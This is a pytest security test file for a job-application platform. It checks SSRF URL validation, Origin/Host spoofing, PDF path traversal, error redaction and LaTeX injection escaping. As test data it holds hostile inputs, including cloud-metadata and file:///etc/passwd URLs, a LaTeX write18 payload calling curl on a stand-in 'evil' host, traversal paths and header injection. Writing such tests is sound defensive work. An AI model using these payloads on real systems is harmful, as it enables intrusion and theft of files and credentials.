from __future__ import annotations

import asyncio
import os
import re
import socket
import threading
import time
from collections.abc import Callable
from pathlib import Path
from typing import Any
from unittest.mock import MagicMock

import pytest
import requests
from fastapi.testclient import TestClient

from ats_platform.api import server, workers
from ats_platform.core.config import ROOT_DIR
from ats_platform.core.db import DatabaseManager
from ats_platform.core.schemas import JobRecord, JobStatus, WorkerStatus
from ats_platform.latex import generator
from ats_platform.scrapers import ats_boards, resilient_extractor


def _mock_http_response(
    status_code: int = 200,
    text: str = "",
    json_data: Any = None,
    headers: dict[str, str] | None = None,
    encoding: str = "utf-8",
    content: bytes | None = None,
    url: str = "",
) -> MagicMock:
    resp = MagicMock()
    resp.status_code = status_code
    resp.text = text
    resp.headers = headers or {}
    resp.encoding = encoding
    resp.url = url
    resp.json.return_value = json_data
    raw = (
        content
        if content is not None
        else text.encode(encoding if encoding != "bogus-charset-999" else "utf-8", errors="replace")
    )
    resp.content = raw
    resp.iter_content.return_value = [raw[i : i + 1024] for i in range(0, len(raw), 1024)]
    resp.close.return_value = None
    return resp


def _public_addrinfo(host: str, port: int, type: int = 0) -> list[tuple[Any, ...]]:
    return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port))]


def _build_client(tmp_db: DatabaseManager, monkeypatch: pytest.MonkeyPatch) -> TestClient:
    monkeypatch.setattr(server, "get_cached_ollama_status", lambda model="": (False, False))
    monkeypatch.setattr(server, "GEMINI_API_KEY", "")
    return TestClient(server.create_app(db_manager=tmp_db, demo_mode=True))


# ---------------------------------------------------------------------------
# 1. SSRF & Scraper Adversarial Tests
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "bad_url",
    [
        "",
        "file:///etc/passwd",
        "gopher://127.0.0.1:6379/_INFO",
        "javascript:alert(1)",
        "ftp://example.com/job.html",
        "http://127.0.0.1/",
        "http://10.0.0.1/",
        "http://100.64.0.1/",
        "http://100.100.100.200/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/",
        "http://172.16.0.1/",
        "http://192.168.1.1/",
        "http://198.18.0.1/",
        "http://224.0.0.1/",
        "http://240.0.0.1/",
        "http://255.255.255.255/",
        "http://0.0.0.0/",
        "http://[::1]/",
        "http://[::]/",
        "http://[fe80::1]/",
        "http://[fe80::1%25eth0]/",
        "http://[fc00::1]/",
        "http://[ff02::1]/",
        "http://[::ffff:127.0.0.1]/",
        "http://[::ffff:10.0.0.1]/",
        "http://[::ffff:169.254.169.254]/",
        "http://[::ffff:100.64.0.1]/",
        "http://[::ffff:224.0.0.1]/",
        "http://[64:ff9b::127.0.0.1]/",
        "http://[64:ff9b:1::1]/",
        "http://[2002:7f00:1::]/",
        "http://[::127.0.0.1]/",
        "http://2130706433/",
        "http://0x7f000001/",
        "http://0177.0.0.1/",
        "http://127.1/",
        "http://localhost./",
        "http://metadata.internal./",
        "http://printer.local./",
        "http://service.home.arpa/",
        "http://ip6-localhost/",
        "http://example.com@127.0.0.1/",
        "http://user:pass@93.184.216.34/",
        "http://127.0.0.1\\@example.com/",
        "http://93.184.216.34:99999/",
        "http://93.184.216.34/a\r\nX-Injected: 1",
        "http://93.184.216.34/\x00evil",
    ],
)
def test_ssrf_blocks_adversarial_urls(bad_url: str) -> None:
    with pytest.raises(ValueError):
        resilient_extractor.validate_public_http_url(bad_url)


def test_ssrf_blocks_mixed_dns_resolution_and_allows_all_public(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(
        socket,
        "getaddrinfo",
        lambda host, port, type=0: [
            (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port)),
            (socket.AF_INET6, socket.SOCK_STREAM, 6, "", ("::ffff:127.0.0.1", port)),
        ],
    )
    with pytest.raises(ValueError, match="Blocked non-public resolved IP"):
        resilient_extractor.validate_public_http_url("https://dual-stack-evil.example.com/")

    monkeypatch.setattr(
        socket,
        "getaddrinfo",
        lambda host, port, type=0: [
            (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port)),
            (
                socket.AF_INET6,
                socket.SOCK_STREAM,
                6,
                "",
                ("2606:2800:220:1:248:1893:25c8:1946", port),
            ),
        ],
    )
    assert (
        resilient_extractor.validate_public_http_url("https://public.example.com/job")
        == "https://public.example.com/job"
    )


def test_safe_http_get_revalidates_every_redirect_hop_and_handles_bad_charset(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(socket, "getaddrinfo", _public_addrinfo)
    session = MagicMock()
    monkeypatch.setattr(resilient_extractor, "get_thread_http_session", lambda: session)

    session.get.side_effect = [
        _mock_http_response(302, headers={"Location": "https://hop2.example.com/path"}),
        _mock_http_response(307, headers={"Location": "http://[::ffff:169.254.169.254]/meta"}),
    ]
    with pytest.raises(ValueError, match="Blocked non-public IP"):
        resilient_extractor.safe_http_get("https://hop1.example.com/start")
    assert session.get.call_count == 2

    session.get.side_effect = [
        _mock_http_response(301, headers={"Location": "file:///etc/passwd"}),
    ]
    with pytest.raises(ValueError, match="Unsupported URL scheme"):
        resilient_extractor.safe_http_get("https://hop1.example.com/file")

    # Invalid charset header falls back to UTF-8 without crashing
    session.get.side_effect = None
    session.get.return_value = _mock_http_response(
        200,
        content=b"Hello world" * 20,
        encoding="bogus-charset-999",
    )
    resp = resilient_extractor.safe_http_get("https://example.com/ok", max_bytes=32)
    assert len(resp.text) == 32
    assert resp.text.startswith("Hello world")

    with pytest.raises(ValueError, match="max_bytes"):
        resilient_extractor.safe_http_get("https://example.com/ok", max_bytes=0)
    with pytest.raises(ValueError, match="max_redirects"):
        resilient_extractor.safe_http_get("https://example.com/ok", max_redirects=-1)


def test_extract_job_details_resilient_to_malformed_jsonld_and_null_bytes(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    malformed_html = (
        "<html><head>\x00"
        '<script type="APPLICATION/LD+JSON; charset=utf-8">{not valid json</script>'
        '<script type="application/ld+json">'
        '{"@type": ["Thing", "JobPosting"], '
        '"title": {"name": "Junior Python Engineer"}, '
        '"hiringOrganization": [{"name": "SafeCorp"}], '
        '"description": ["Build resilient APIs with Python and SQL. "]}'
        "</script>"
        "</head><body><p>Fallback</p></body></html>"
    )
    monkeypatch.setattr(
        resilient_extractor,
        "safe_http_get",
        lambda url, timeout=15.0, max_bytes=2_000_000: _mock_http_response(
            200, text=malformed_html
        ),
    )
    title, company, desc = resilient_extractor.extract_job_details_from_url(
        "HTTPS://example.com/job"
    )
    assert title == "Junior Python Engineer"
    assert company == "SafeCorp"
    assert "resilient APIs" in desc


def test_ats_boards_reject_bad_slugs_poisoned_urls_and_oversized_responses(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    session = MagicMock()
    monkeypatch.setattr(ats_boards, "get_thread_http_session", lambda: session)

    for bad_slug in ("", "../../etc/passwd", "acme?redirect=1", "acme#frag", "-bad"):
        assert ats_boards.fetch_greenhouse_board(bad_slug) == []
        assert ats_boards.fetch_lever_board(bad_slug) == []
        assert ats_boards.fetch_ashby_board(bad_slug) == []
        assert ats_boards.fetch_workable_board(bad_slug) == []
    assert session.get.call_count == 0
    assert session.post.call_count == 0

    # Oversized Content-Length rejected
    session.get.return_value = _mock_http_response(
        200,
        json_data={"jobs": []},
        headers={"Content-Length": str(ats_boards._MAX_ATS_RESPONSE_BYTES + 1)},
    )
    assert ats_boards.fetch_greenhouse_board("acme") == []

    # Poisoned job URL stripped and malformed non-dict items ignored
    session.get.return_value = _mock_http_response(
        200,
        json_data={
            "jobs": [
                "not-a-dict",
                {
                    "title": "Junior Software Engineer",
                    "location": "invalid-location-type",
                    "absolute_url": "javascript:alert(1)",
                    "content": "<p>Build backend systems.</p>",
                },
                {
                    "title": "Junior Python Developer",
                    "location": {"name": "Porto, Portugal"},
                    "absolute_url": "http://127.0.0.1:8080/internal",
                    "content": "<p>Python API role.</p>",
                },
            ]
        },
    )
    jobs = ats_boards.fetch_greenhouse_board("acme")
    assert len(jobs) == 2
    assert all(j.url == "" for j in jobs)

    # Non-finite timestamps handled cleanly
    assert ats_boards._epoch_ms_to_date_str(float("inf")) == ""
    assert ats_boards._epoch_ms_to_date_str(float("nan")) == ""


# ---------------------------------------------------------------------------
# 2. FastAPI Origin/Host, PDF Path Traversal, and Structured Error Tests
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "bad_origin",
    [
        "",
        "null",
        "https://evil.example.com",
        "http://localhost.evil.com",
        "http://127.0.0.1.evil.com:5050",
        "http://localhost:80@evil.com",
        "http://127.0.0.1:5050@evil.com",
        "http://localhost:badport",
        "http://localhost:99999",
        "http://localhost:",
        "http://localhost/path",
        "ftp://localhost:5050",
    ],
)
def test_api_rejects_spoofed_origins_with_structured_403(
    tmp_db: DatabaseManager,
    monkeypatch: pytest.MonkeyPatch,
    bad_origin: str,
) -> None:
    client = _build_client(tmp_db, monkeypatch)
    resp = client.get("/api/status", headers={"Origin": bad_origin})
    assert resp.status_code == 403
    body = resp.json()
    assert body["error"] == "forbidden"
    assert body["status_code"] == 403
    assert "detail" in body


@pytest.mark.parametrize(
    "bad_host",
    [
        "evil.example.com",
        "localhost.evil.com",
        "127.0.0.1.evil.com:5050",
        "evil.com@127.0.0.1",
        "localhost/evil",
        "localhost:badport",
        "localhost:99999",
        "localhost:",
    ],
)
def test_api_rejects_spoofed_hosts_with_structured_403(
    tmp_db: DatabaseManager,
    monkeypatch: pytest.MonkeyPatch,
    bad_host: str,
) -> None:
    client = _build_client(tmp_db, monkeypatch)
    resp = client.get("/api/status", headers={"Host": bad_host})
    assert resp.status_code == 403
    assert resp.json()["error"] == "forbidden"


def test_api_accepts_valid_case_insensitive_and_ipv6_origins_and_hosts(
    tmp_db: DatabaseManager,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    client = _build_client(tmp_db, monkeypatch)
    for origin in ("HTTP://LOCALHOST:5050", "http://127.0.0.1:5050", "http://[::1]:5050"):
        resp = client.get("/api/status", headers={"Origin": origin})
        assert resp.status_code == 200
        assert "hybrid_funnel" in resp.json()

    for host in ("LOCALHOST:5050", "127.0.0.1:5050", "[::1]:5050"):
        resp = client.get("/api/status", headers={"Host": host})
        assert resp.status_code == 200


@pytest.mark.parametrize(
    "bad_path",
    [
        "../secret.pdf",
        "..\\..\\secret.pdf",
        "cv.pdf\x00.pdf",
        "\\\\127.0.0.1\\share\\cv.pdf",
        "//127.0.0.1/share/cv.pdf",
        "C:secret.pdf",
        "cv.pdf:secret",
        "CON.pdf",
    ],
)
def test_api_pdf_download_blocks_traversal_variants(
    tmp_path: Path,
    tmp_db: DatabaseManager,
    job_factory: Callable[..., JobRecord],
    monkeypatch: pytest.MonkeyPatch,
    bad_path: str,
) -> None:
    apps_dir = tmp_path / "apps"
    apps_dir.mkdir()
    monkeypatch.setattr(server, "APPLICATIONS_DIR", apps_dir)

    tmp_db.upsert_job(
        job_factory(id="trav1", status=JobStatus.APPROVED, cv_path=bad_path),
        deduplicate=False,
    )
    client = _build_client(tmp_db, monkeypatch)
    resp = client.get("/api/job/trav1/download/cv")
    assert resp.status_code == 403
    assert resp.json()["error"] == "forbidden"


def test_api_pdf_download_blocks_non_pdf_invalid_doctype_and_symlink_escape(
    tmp_path: Path,
    tmp_db: DatabaseManager,
    job_factory: Callable[..., JobRecord],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    apps_dir = tmp_path / "apps"
    apps_dir.mkdir()
    monkeypatch.setattr(server, "APPLICATIONS_DIR", apps_dir)

    tex_file = apps_dir / "cv.tex"
    tex_file.write_text("secret tex", encoding="utf-8")
    tmp_db.upsert_job(
        job_factory(id="sym1", status=JobStatus.APPROVED, cv_path=str(tex_file)),
        deduplicate=False,
    )
    client = _build_client(tmp_db, monkeypatch)

    assert client.get("/api/job/sym1/download/invalid_type").status_code == 400
    assert client.get("/api/job/sym1/download/cv").status_code == 403

    outside_pdf = tmp_path / "outside.pdf"
    outside_pdf.write_bytes(b"%PDF-1.4 outside")
    link_path = apps_dir / "escape.pdf"
    try:
        os.symlink(outside_pdf, link_path)
    except (OSError, NotImplementedError):
        # Windows environments without Developer Mode / symlink privilege skip symlink creation.
        return

    tmp_db.update_job("sym1", {"cv_path": str(link_path)})
    resp = client.get("/api/job/sym1/download/cv")
    assert resp.status_code == 403


def test_api_sanitizes_errors_and_never_leaks_paths_or_tracebacks(
    tmp_db: DatabaseManager,
    job_factory: Callable[..., JobRecord],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    tmp_db.upsert_job(job_factory(id="err1", status=JobStatus.APPROVED), deduplicate=False)
    client = _build_client(tmp_db, monkeypatch)

    # 422 validation error structured JSON
    val_resp = client.get("/api/jobs?min_score=999")
    assert val_resp.status_code == 422
    assert val_resp.json()["error"] == "validation_error"

    # 500 generation error redacts local paths & tracebacks
    def _boom_gen(job: JobRecord, demo_mode: bool = False) -> Any:
        raise RuntimeError(
            "Failed reading C:\\Users\\alice\\secret\\cv.tex and /home/alice/secret/app.py"
        )

    monkeypatch.setattr(server, "generate_application_documents", _boom_gen)
    gen_resp = client.post("/api/job/err1/generate_application")
    assert gen_resp.status_code == 500
    detail = gen_resp.json()["detail"]
    assert gen_resp.json()["error"] == "internal_error"
    assert "alice" not in detail
    assert "C:\\Users" not in detail
    assert "/home/alice" not in detail

    # 502 reextract traceback stripped
    def _boom_reextract(job: JobRecord) -> JobRecord:
        raise requests.RequestException(
            'Traceback (most recent call last):\n  File "/home/alice/x.py", line 1'
        )

    monkeypatch.setattr(server, "reextract_job_from_url", _boom_reextract)
    rex_resp = client.post("/api/job/err1/reextract")
    assert rex_resp.status_code == 502
    assert "Traceback" not in rex_resp.json()["detail"]
    assert "/home/alice" not in rex_resp.json()["detail"]


# ---------------------------------------------------------------------------
# 3. Worker Concurrency, Cancellation & SSE Resilience Tests
# ---------------------------------------------------------------------------


def test_worker_manager_prevents_concurrent_duplicate_starts_and_recovers(
    tmp_db: DatabaseManager,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    started_evt = threading.Event()
    release_evt = threading.Event()

    def _blocking_sweep(
        db: DatabaseManager,
        limit: int = 50,
        should_cancel: Callable[[], bool] | None = None,
        on_progress: Callable[[dict[str, Any]], None] | None = None,
    ) -> dict[str, int]:
        started_evt.set()
        release_evt.wait(timeout=3.0)
        if on_progress:
            # Attempt a progress update while CANCELLING to ensure no status regression.
            on_progress({"checked": 1, "total": 1, "expired_archived": 0})
        return {"checked": 1, "expired_archived": 0, "still_live": 1}

    monkeypatch.setattr(workers, "run_expired_sweeper", _blocking_sweep)
    broadcaster = workers.SSEBroadcaster()
    manager = workers.WorkerManager(db=tmp_db, broadcaster=broadcaster)

    barrier = threading.Barrier(6)
    results: list[bool] = []
    res_lock = threading.Lock()

    def _contender() -> None:
        barrier.wait(timeout=2.0)
        started, _ = manager.start_worker("sweep_expired", limit=50)
        with res_lock:
            results.append(started)

    threads = [threading.Thread(target=_contender) for _ in range(6)]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=3.0)

    assert results.count(True) == 1
    assert results.count(False) == 5
    assert started_evt.wait(timeout=2.0)

    cancelling = manager.stop_worker("sweep_expired")
    assert cancelling["status"] == WorkerStatus.CANCELLING.value

    release_evt.set()
    deadline = time.monotonic() + 3.0
    while time.monotonic() < deadline:
        st = manager.get_all_states()["sweep_expired"]
        if st["status"] in (WorkerStatus.CANCELLED.value, WorkerStatus.COMPLETED.value):
            break
        time.sleep(0.02)

    final_state = manager.get_all_states()["sweep_expired"]
    assert final_state["status"] == WorkerStatus.CANCELLED.value

    # Stale run_id updates must be ignored without mutating state.
    manager.transition_worker_state(
        "sweep_expired",
        WorkerStatus.ERROR,
        message="stale error",
        run_id=0,
    )
    assert manager.get_all_states()["sweep_expired"]["status"] == WorkerStatus.CANCELLED.value


def test_worker_sanitizes_exception_and_sse_ignores_closed_loop(
    tmp_db: DatabaseManager,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    def _failing_sweep(*args: Any, **kwargs: Any) -> dict[str, int]:
        raise RuntimeError("Disk failure at C:\\Users\\alice\\private\\ats.db")

    monkeypatch.setattr(workers, "run_expired_sweeper", _failing_sweep)
    broadcaster = workers.SSEBroadcaster()
    manager = workers.WorkerManager(db=tmp_db, broadcaster=broadcaster)

    started, _ = manager.start_worker("sweep_expired", limit=50)
    assert started is True

    deadline = time.monotonic() + 3.0
    while time.monotonic() < deadline:
        st = manager.get_all_states()["sweep_expired"]
        if st["status"] == WorkerStatus.ERROR.value:
            break
        time.sleep(0.02)

    err_state = manager.get_all_states()["sweep_expired"]
    assert err_state["status"] == WorkerStatus.ERROR.value
    assert "alice" not in err_state["message"]
    assert "<redacted-path>" in err_state["message"]

    # SSEBroadcaster must not raise when loop.call_soon_threadsafe hits a closed loop.
    fake_loop = MagicMock(spec=asyncio.AbstractEventLoop)
    fake_loop.is_running.return_value = True
    fake_loop.call_soon_threadsafe.side_effect = RuntimeError("Event loop is closed")
    broadcaster.attach_loop(fake_loop)
    broadcaster._subscribers.add(asyncio.Queue(maxsize=4))
    broadcaster.publish("worker_state", {"status": "IDLE"})


# ---------------------------------------------------------------------------
# 4. LaTeX Injection & Path Confinement Tests
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "payload",
    [
        r"\write18{id}",
        r"\immediate\write18{curl http://evil}",
        r"\input{/etc/passwd}",
        r"\include{secret}",
        r"\catcode`\@=0",
        r"\openout\myfile=pwn.sh",
        r"nested{\\{evil}}",
        "^^5cinput{/etc/passwd}",
    ],
)
def test_latex_escaping_neutralizes_injection_payloads(payload: str) -> None:
    escaped = generator.escape_latex(payload, preserve_commands=False)
    assert not re.search(
        r"(?<!textbackslash\{\})\\(?:write18|input|include|immediate|catcode|openout)\b",
        escaped,
        flags=re.IGNORECASE,
    )
    assert "\\textbackslash{}" in escaped or "\\textasciicircum{}" in escaped

    preserved = generator.escape_latex(payload, preserve_commands=True)
    assert not re.search(
        r"(?<!\})\\(?:write18|input|include|immediate|catcode|openout)\b",
        preserved,
        flags=re.IGNORECASE,
    )


def test_latex_rendering_prevents_token_expansion_control_chars_and_bad_urls(
    demo_profile: dict[str, Any],
    job_factory: Callable[..., JobRecord],
) -> None:
    demo_profile["identification"]["linkedin_url"] = "javascript:alert(1)"
    demo_profile["identification"]["github_url"] = "https://github.com/user/{bad}#frag"

    job = job_factory(
        title="VAR_COMPANY_NAME\n\n\\input{/etc/passwd}\x00\u202e",
        company="Acme \\write18{whoami}",
        cover_letter_company_hook="Line1\n\nLine2 with \\catcode`\\@=0",
        cover_letter_technical_bridge="VAR_JOB_TITLE bridge",
    )
    cv_tex = generator._render_cv_tex(job, demo_profile, compact_level=0)
    cl_tex = generator._render_cover_letter_tex(job, demo_profile, compact_level=0)

    assert "javascript:" not in cv_tex
    assert "javascript:" not in cl_tex
    assert "%7Bbad%7D%23frag" in cv_tex
    assert "\x00" not in cl_tex
    assert "\u202e" not in cl_tex
    assert "\n\n\\textbackslash{}input" not in cl_tex
    assert r"\textbackslash{}write18\{whoami\}" in cl_tex


def test_generate_application_documents_confines_output_folder(
    tmp_path: Path,
    job_factory: Callable[..., JobRecord],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    apps_dir = tmp_path / "apps"
    apps_dir.mkdir()
    fake_bin = tmp_path / "tectonic"
    fake_bin.write_text("", encoding="utf-8")

    monkeypatch.setattr(generator, "APPLICATIONS_DIR", apps_dir)
    monkeypatch.setattr(generator, "_find_tectonic_binary", lambda: fake_bin)
    monkeypatch.setattr(
        generator,
        "_compile_tex_to_pdf",
        lambda tex_path, tectonic_bin: (
            tex_path.with_suffix(".pdf").write_bytes(b"%PDF-1.4") and tex_path.with_suffix(".pdf"),
            1,
        ),
    )

    job = job_factory(id="../../outside_escape", company="../Evil", title="..\\Role")
    artifacts = generator.generate_application_documents(job, demo_mode=True)
    assert artifacts.output_dir.resolve().is_relative_to(apps_dir.resolve())


# ---------------------------------------------------------------------------
# 5. Web UI XSS, Hybrid Funnel, README Polish & DB Isolation Checks
# ---------------------------------------------------------------------------


def test_web_ui_eliminates_xss_sinks_and_exposes_hybrid_funnel() -> None:
    app_js = (ROOT_DIR / "web" / "app.js").read_text(encoding="utf-8")
    index_html = (ROOT_DIR / "web" / "index.html").read_text(encoding="utf-8")
    styles_css = (ROOT_DIR / "web" / "styles.css").read_text(encoding="utf-8")

    forbidden_sinks = (
        ".innerHTML",
        ".outerHTML",
        "insertAdjacentHTML",
        "document.write(",
        "eval(",
        "new Function(",
    )
    for sink in forbidden_sinks:
        assert sink not in app_js, f"Unsafe DOM/JS sink '{sink}' found in web/app.js"

    # Hybrid funnel indicators must be present in both HTML and JS.
    assert "describeFunnelLayer" in app_js
    assert "L3 Cloud" in app_js
    assert "L2 Local" in app_js
    assert "L1 Rules" in app_js
    assert 'id="funnel-pill"' in index_html
    assert 'id="modal-funnel-badge"' in index_html
    assert 'id="modal-ai-reasoning"' in index_html

    # Guard audit invariants: no VAR_ or << template tokens in web assets.
    for filename, content in (
        ("index.html", index_html),
        ("app.js", app_js),
        ("styles.css", styles_css),
    ):
        assert "VAR_" not in content, f"Template token VAR_ leaked into {filename}"
        assert "<<" not in content, f"Template token << leaked into {filename}"


def test_web_assets_and_readme_are_english_and_em_dash_free() -> None:
    readme = (ROOT_DIR / "README.md").read_text(encoding="utf-8")
    index_html = (ROOT_DIR / "web" / "index.html").read_text(encoding="utf-8")
    app_js = (ROOT_DIR / "web" / "app.js").read_text(encoding="utf-8")

    assert "\u2014" not in readme, "README.md must not contain em dashes"
    assert "\u2014" not in index_html, "web/index.html must not contain em dashes"
    assert "mermaid" in readme.lower()
    assert "3-Layer Hybrid AI Funnel" in readme

    pt_tokens = (
        "recrutamento",
        "notas_pessoais",
        "pontos_fortes",
        "pontos_atencao",
        "candidatura",
        "carregar vagas",
        "sem resultados",
        "fechar modal",
    )
    for name, content in (("index.html", index_html), ("app.js", app_js), ("README.md", readme)):
        lower = content.lower()
        for token in pt_tokens:
            assert token not in lower, f"Portuguese token '{token}' found in {name}"
